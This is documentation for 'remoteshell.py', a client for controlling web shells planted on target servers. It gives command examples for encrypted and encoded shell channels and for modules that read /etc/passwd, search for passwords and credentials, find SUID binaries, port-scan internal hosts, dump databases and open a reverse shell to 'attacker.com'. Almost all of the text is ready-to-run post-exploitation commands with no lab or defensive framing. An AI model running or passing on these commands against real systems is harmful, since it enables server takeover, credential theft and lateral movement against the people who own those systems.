# RemoteShell Client Documentation

## Overview

`remoteshell.py` is an interactive HTTP client for connecting to web shells with rich terminal UI, module system, and encryption support.

## Basic Usage

```bash
python3 remoteshell.py <url> [options]
```

### Required Arguments

- `url` - Target webshell URL (e.g., http://target.com/shell.php)

### Common Options

```
--password PASSWORD      Shell password (required for encrypted shells)
--param PARAM           Command parameter name (default: auto-detect)
--method METHOD         HTTP method: GET or POST (default: GET)
--encoding ENC          Encoding: url, base64, raw (default: url)
--encrypt               Enable encrypted communication
--timeout SECONDS       Request timeout (default: 30)
--no-verify-ssl         Disable SSL certificate verification
```

## Connection Examples

### Basic Connection

```bash
python3 remoteshell.py http://target.com/shell.php --password secret
```

### Encrypted Connection

```bash
python3 remoteshell.py http://target.com/shell.php \
    --encrypt --password secret --param cmdparam
```

### POST Method with Base64

```bash
python3 remoteshell.py http://target.com/shell.php \
    --method POST --encoding base64 --password secret
```

### Custom Headers and Authentication

```bash
python3 remoteshell.py http://target.com/shell.php \
    --password secret \
    --header "Authorization: Bearer token123" \
    --header "X-Custom: value"
```

### Through Proxy

```bash
python3 remoteshell.py http://target.com/shell.php \
    --password secret \
    --proxy http://proxy.com:8080
```

## Interactive Mode

Once connected, you'll see:

```
╔══════════════════════════════════════════════════════════╗
║       RemoteShell - Interactive Web Shell Client         ║
╚══════════════════════════════════════════════════════════╝

[Target]:       http://target.com/shell.php
[Method]:       GET
[Encoding]:     url
[Timeout]:      30s
[OK] SSL Verify:        Yes

[+] Connection Established to http://target.com/shell.php

[*] Type 'exit' or 'quit' to close, Ctrl+C to interrupt
[*] Type ':help' to see available modules and commands

[remote] $
```

## Basic Commands

### Execute Shell Commands

```bash
[remote] $ ls -la
[remote] $ pwd
[remote] $ whoami
[remote] $ cat /etc/passwd
```

### Built-in Commands

```bash
exit, quit          # Exit the shell
:help               # Show help
```

## Module System

RemoteShell includes 6 powerful operation modules accessed with `:` prefix.

### File Operations Module

```bash
# Read file
:cat /path/to/file
:cat /etc/passwd

# Write file
:write /path/to/file "content here"
:write /tmp/test.txt "Hello World"

# Delete file
:rm /path/to/file
:rm /tmp/test.txt

# List directory
:ls /path/to/dir
:ls /var/www/html

# Search files
:find /path --name "*.php"
:find /var/www --name "config*"

# Grep in files
:grep "password" /var/www/*.php
:grep "admin" /etc --recursive

# Download file (display base64)
:download /etc/passwd
```

### System Operations Module

```bash
# System information
:sysinfo

# List processes
:ps
:ps --detail

# Environment variables
:env
:env PATH

# List services
:services

# Check user
:whoami

# Get hostname
:hostname
```

### Network Operations Module

```bash
# Port scan
:portscan 192.168.1.1 1-1000
:portscan target.com 80,443,8080

# Network interfaces
:ifconfig

# HTTP request
:curl https://example.com
:curl https://api.example.com/data --method POST

# Reverse shell
:revshell attacker.com 4444

# Netstat
:netstat
```

### SQL Operations Module

```bash
# MySQL connection
:mysql --host localhost --user root --password secret --database mydb

# Execute query
:query "SELECT * FROM users"
:query "SHOW DATABASES"

# PostgreSQL connection
:pgsql --host localhost --user postgres --password secret --database mydb
```

### Audit Operations Module

```bash
# Find SUID files
:findsuid /
:findsuid /usr/bin

# Find SGID files
:findsgid /
:findsgid /usr/local

# PHP info (if available)
:phpinfo

# Read passwd file
:passwd

# Find config files
:findconfig /var/www
:findconfig /etc

# Search for credentials
:findcreds /var/www
:findcreds /home
```

## Command History

RemoteShell supports command history (if readline is available):

- **Up Arrow**: Previous command
- **Down Arrow**: Next command
- **Ctrl+R**: Search history
- **Tab**: Auto-completion (basic)

## Encoding Options

### URL Encoding (Default)

```bash
python3 remoteshell.py http://target.com/shell.php --encoding url
```

Encodes special characters for safe HTTP transmission.

### Base64 Encoding

```bash
python3 remoteshell.py http://target.com/shell.php --encoding base64
```

Use with shells that expect base64-encoded input.

### Raw (No Encoding)

```bash
python3 remoteshell.py http://target.com/shell.php --encoding raw
```

Send commands without encoding.

## Encryption

### AES-256-GCM Encrypted Shells

For shells generated with `--type encrypted`:

```bash
python3 remoteshell.py http://target.com/shell.php \
    --encrypt \
    --password secret \
    --param cmdparam
```

Commands are automatically encrypted using AES-256-GCM.

### Encryption Features

- **Authenticated Encryption**: Detects tampering
- **PBKDF2 Key Derivation**: 100k iterations
- **Automatic Packet Encoding**: No manual encryption needed

## Non-Interactive Mode

Execute single commands:

```bash
# Execute one command and exit
python3 remoteshell.py http://target.com/shell.php \
    --password secret \
    --command "whoami"
```

## Scripting Mode

Run script file:

```bash
python3 remoteshell.py http://target.com/shell.php \
    --password secret \
    --script commands.txt
```

Where `commands.txt` contains:
```
whoami
pwd
ls -la
cat /etc/passwd
```

## Logging

Enable logging to file:

```bash
python3 remoteshell.py http://target.com/shell.php \
    --password secret \
    --log session.log
```

All commands and responses will be logged to `session.log`.

## Advanced Options

### Retry Configuration

```bash
python3 remoteshell.py http://target.com/shell.php \
    --password secret \
    --max-retries 5 \
    --timeout 60
```

### SSL Configuration

```bash
# Disable SSL verification (not recommended)
python3 remoteshell.py https://target.com/shell.php \
    --password secret \
    --no-verify-ssl

# With client certificate
python3 remoteshell.py https://target.com/shell.php \
    --password secret \
    --cert client.crt \
    --key client.key
```

### Custom User Agent

```bash
python3 remoteshell.py http://target.com/shell.php \
    --password secret \
    --header "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
```

## Troubleshooting

### Connection Failed

```bash
# Check connectivity
curl http://target.com/shell.php

# Try with verbose mode
python3 remoteshell.py http://target.com/shell.php --password secret --verbose
```

### Wrong Parameter Name

```bash
# Try auto-detection
python3 remoteshell.py http://target.com/shell.php --password secret

# Or specify explicitly
python3 remoteshell.py http://target.com/shell.php --password secret --param cmd
```

### Encryption Errors

```bash
# Ensure cryptography is installed
pip install cryptography

# Verify cipher matches shell generation
python3 remoteshell.py http://target.com/shell.php \
    --encrypt --password secret --cipher aes-gcm
```

### Timeout Errors

```bash
# Increase timeout
python3 remoteshell.py http://target.com/shell.php \
    --password secret --timeout 120
```

## Tips and Best Practices

1. **Always use encryption** with `--encrypt` flag
2. **Use HTTPS** when possible for additional transport security
3. **Strong passwords** - 16+ characters
4. **Log sessions** for documentation with `--log`
5. **Test connectivity** before interactive mode
6. **Clean output** - redirect errors: `2>/dev/null`

## Output Formatting

RemoteShell uses Rich library for beautiful output:

- **Color-coded** responses
- **Panels** for module output
- **Tables** for structured data
- **Progress indicators** for long operations

## Module Output Examples

### File Listing

```
[remote] $ :ls /var/www

╭─────────────── Module Output ───────────────╮
│                                              │
│ drwxr-xr-x  4 root root  4096 Nov  1 10:00  │
│ drwxr-xr-x  2 www  www   4096 Nov  1 10:00  │
│ -rw-r--r--  1 www  www    156 Nov  1 10:00  │
│                                              │
╰──────────────────────────────────────────────╯
```

### System Info

```
[remote] $ :sysinfo

╭─────────────── Module Output ───────────────╮
│                                              │
│ OS: Linux                                    │
│ Kernel: 5.15.0-53-generic                   │
│ Hostname: webserver                          │
│ CPU: Intel(R) Xeon(R) CPU                   │
│                                              │
╰──────────────────────────────────────────────╯
```

## See Also

- [GENERATORS.md](GENERATORS.md) - Shell generation
- [MODULES.md](MODULES.md) - Detailed module documentation
- [SETUP.md](SETUP.md) - Installation guide
